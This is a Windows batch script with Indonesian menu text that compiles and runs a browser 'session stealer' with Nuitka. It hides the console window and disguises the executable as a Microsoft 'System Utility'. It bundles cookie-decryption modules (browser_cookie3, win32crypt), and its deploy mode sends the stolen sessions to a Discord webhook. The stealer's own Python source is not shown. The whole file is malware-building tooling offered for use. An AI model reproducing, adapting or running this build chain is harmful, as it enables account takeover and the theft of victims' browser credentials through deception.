@echo off
setlocal enabledelayedexpansion

:: =============================================
:: BUILD SCRIPT SESSION STEALER (ADAPTIF)
:: =============================================

:menu
cls
echo =============================================
echo   SESSION STEALER BUILDER
echo =============================================
echo.
echo Pilih opsi:
echo   1. Build + Deploy (kirim ke Discord, normal)
echo   2. Build + Test (simpan ke lokal, --test)
echo   3. Build saja (tanpa menjalankan)
echo   4. Keluar
echo.
set /p choice="Masukkan pilihan (1-4): "

if "%choice%"=="1" goto deploy
if "%choice%"=="2" goto test
if "%choice%"=="3" goto buildonly
if "%choice%"=="4" goto keluar
echo Pilihan tidak valid, coba lagi.
pause
goto menu

:deploy
set MODE_FLAG=
set MODE_NAME=Deploy (Discord)
goto build

:test
set MODE_FLAG=--test
set MODE_NAME=Test (Local)
goto build

:buildonly
set MODE_FLAG=
set MODE_NAME=Build Only
goto build

:build
echo.
echo =============================================
echo Memulai build untuk mode: %MODE_NAME%
echo =============================================

:: Cek apakah Nuitka terinstall
where nuitka >nul 2>&1
if %errorlevel% neq 0 (
    echo Installing Nuitka...
    pip install nuitka >nul
)

:: Buat folder dist jika belum ada
if not exist "dist" mkdir "dist"

:: Build dengan Nuitka
echo Building executable with Nuitka...
nuitka ^
    --onefile ^
    --standalone ^
    --windows-console-mode=disable ^
    --output-dir=dist ^
    --windows-product-name="SessionStealer" ^
    --windows-company-name="Microsoft" ^
    --windows-file-version=1.0.0 ^
    --windows-file-description="System Utility" ^
    --include-module=requests ^
    --include-module=win32crypt ^
    --include-module=cryptography ^
    --include-module=Crypto ^
    --include-module=browser_cookie3 ^
    --include-package=browser_cookie3 ^
    session_stealer.py

:: Cek apakah build berhasil
if not exist "dist\session_stealer.exe" (
    echo.
    echo =============================================
    echo BUILD FAILED! Periksa error di atas.
    echo =============================================
    echo Tekan sembarang tombol untuk kembali ke menu.
    pause >nul
    goto menu
)

echo.
echo =============================================
echo BUILD SUCCESSFUL!
echo =============================================

:: Jika hanya build, selesai
if "%choice%"=="3" (
    echo.
    echo File executable: dist\session_stealer.exe
    echo Tekan sembarang tombol untuk kembali ke menu.
    pause >nul
    goto menu
)

:: Jalankan sesuai mode
echo.
echo =============================================
echo Menjalankan Session Stealer dengan mode: %MODE_NAME%
echo =============================================
echo.

dist\session_stealer.exe %MODE_FLAG%

echo.
if "%choice%"=="1" (
    echo =============================================
    echo DEPLOY SELESAI!
    echo Cek Discord webhook untuk hasilnya.
    echo =============================================
) else if "%choice%"=="2" (
    echo =============================================
    echo TEST SELESAI!
    echo Cek folder: %TEMP%\session_stealer_test\
    echo =============================================
)

echo.
echo Tekan sembarang tombol untuk kembali ke menu utama.
pause >nul
goto menu

:keluar
echo.
echo Terima kasih telah menggunakan Session Stealer Builder.
pause
exit /b 0